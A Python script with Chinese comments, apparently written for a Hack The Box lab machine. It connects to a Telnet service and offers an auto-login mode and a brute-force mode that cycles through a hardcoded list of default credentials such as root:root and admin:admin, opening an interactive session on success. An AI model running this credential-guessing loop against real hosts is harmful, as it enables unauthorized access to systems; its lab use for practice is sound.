#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
Telnet连接工具 - 连接HTB靶机
"""

import telnetlib
import sys
import time

def connect_telnet(host, port=23, timeout=10):
    """连接Telnet服务"""
    print("=" * 80)
    print("🔌 Telnet连接工具")
    print("=" * 80)
    print()
    print(f"[*] 目标: {host}:{port}")
    print(f"[*] 超时: {timeout}秒")
    print()
    
    try:
        print(f"[*] 正在连接...")
        tn = telnetlib.Telnet(host, port, timeout=timeout)
        print(f"[+] ✅ 连接成功!")
        print()
        
        # 读取欢迎信息
        try:
            welcome = tn.read_until(b":", timeout=3).decode('utf-8', errors='ignore')
            if welcome:
                print("=" * 80)
                print("服务器响应:")
                print("=" * 80)
                print(welcome)
                print("=" * 80)
                print()
        except:
            pass
        
        print("[*] 进入交互模式...")
        print("[*] 提示:")
        print("    - 输入用户名和密码登录")
        print("    - 按 Ctrl+] 然后输入 'quit' 退出")
        print("    - 或按 Ctrl+C 强制退出")
        print()
        print("=" * 80)
        print()
        
        # 交互模式
        tn.interact()
        
        print()
        print("[*] 连接已关闭")
        return True
        
    except ConnectionRefusedError:
        print(f"[-] ❌ 连接被拒绝")
        print(f"[*] 可能原因:")
        print(f"    - 端口{port}未开放")
        print(f"    - 防火墙阻止")
        print(f"    - 服务未运行")
        return False
        
    except TimeoutError:
        print(f"[-] ❌ 连接超时")
        print(f"[*] 可能原因:")
        print(f"    - 网络不通")
        print(f"    - VPN未连接")
        print(f"    - 目标主机离线")
        return False
        
    except Exception as e:
        print(f"[-] ❌ 连接失败: {e}")
        return False


def try_login(host, port=23, username="root", password="root"):
    """尝试自动登录"""
    print("=" * 80)
    print("🔑 自动登录尝试")
    print("=" * 80)
    print()
    print(f"[*] 目标: {host}:{port}")
    print(f"[*] 用户名: {username}")
    print(f"[*] 密码: {password}")
    print()
    
    try:
        tn = telnetlib.Telnet(host, port, timeout=10)
        print(f"[+] 连接成功")
        
        # 等待登录提示
        tn.read_until(b"login: ", timeout=5)
        tn.write(username.encode('ascii') + b"\n")
        print(f"[*] 已发送用户名: {username}")
        
        # 等待密码提示
        tn.read_until(b"Password: ", timeout=5)
        tn.write(password.encode('ascii') + b"\n")
        print(f"[*] 已发送密码: {password}")
        
        # 读取响应
        time.sleep(1)
        response = tn.read_very_eager().decode('utf-8', errors='ignore')
        
        if "incorrect" in response.lower() or "failed" in response.lower():
            print(f"[-] ❌ 登录失败: 用户名或密码错误")
            tn.close()
            return False
        else:
            print(f"[+] ✅ 登录可能成功!")
            print()
            print("=" * 80)
            print("服务器响应:")
            print("=" * 80)
            print(response)
            print("=" * 80)
            print()
            print("[*] 进入交互模式...")
            tn.interact()
            return True
            
    except Exception as e:
        print(f"[-] 登录失败: {e}")
        return False


def brute_force(host, port=23):
    """暴力破解常见凭据"""
    print("=" * 80)
    print("💥 暴力破解 - 尝试常见凭据")
    print("=" * 80)
    print()
    
    # 常见凭据列表
    credentials = [
        ("root", "root"),
        ("root", "toor"),
        ("root", "password"),
        ("root", "123456"),
        ("root", ""),
        ("admin", "admin"),
        ("admin", "password"),
        ("admin", "123456"),
        ("user", "user"),
        ("user", "password"),
        ("guest", "guest"),
        ("test", "test"),
    ]
    
    for username, password in credentials:
        print(f"[*] 尝试: {username}:{password if password else '(空密码)'}")
        
        try:
            tn = telnetlib.Telnet(host, port, timeout=5)
            
            # 等待登录提示
            tn.read_until(b"login: ", timeout=3)
            tn.write(username.encode('ascii') + b"\n")
            
            # 等待密码提示
            tn.read_until(b"Password: ", timeout=3)
            tn.write(password.encode('ascii') + b"\n")
            
            # 读取响应
            time.sleep(1)
            response = tn.read_very_eager().decode('utf-8', errors='ignore')
            
            if "incorrect" not in response.lower() and "failed" not in response.lower():
                print(f"[+] ✅ 成功! 凭据: {username}:{password}")
                print()
                print("=" * 80)
                print("服务器响应:")
                print("=" * 80)
                print(response)
                print("=" * 80)
                print()
                print("[*] 进入交互模式...")
                tn.interact()
                return True
            else:
                print(f"[-] 失败")
                tn.close()
                
        except Exception as e:
            print(f"[-] 错误: {e}")
            continue
    
    print()
    print("[-] ❌ 所有凭据都失败了")
    return False


def main():
    """主函数"""
    host = "10.129.98.72"
    port = 23
    
    if len(sys.argv) > 1:
        if sys.argv[1] == "auto":
            # 自动登录模式
            username = sys.argv[2] if len(sys.argv) > 2 else "root"
            password = sys.argv[3] if len(sys.argv) > 3 else "root"
            try_login(host, port, username, password)
        elif sys.argv[1] == "brute":
            # 暴力破解模式
            brute_force(host, port)
        else:
            print("用法:")
            print("  python connect_telnet.py           # 交互模式")
            print("  python connect_telnet.py auto [user] [pass]  # 自动登录")
            print("  python connect_telnet.py brute     # 暴力破解")
    else:
        # 交互模式
        connect_telnet(host, port)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] 用户中断")
    except Exception as e:
        print(f"\n[-] 错误: {e}")
        import traceback
        traceback.print_exc()
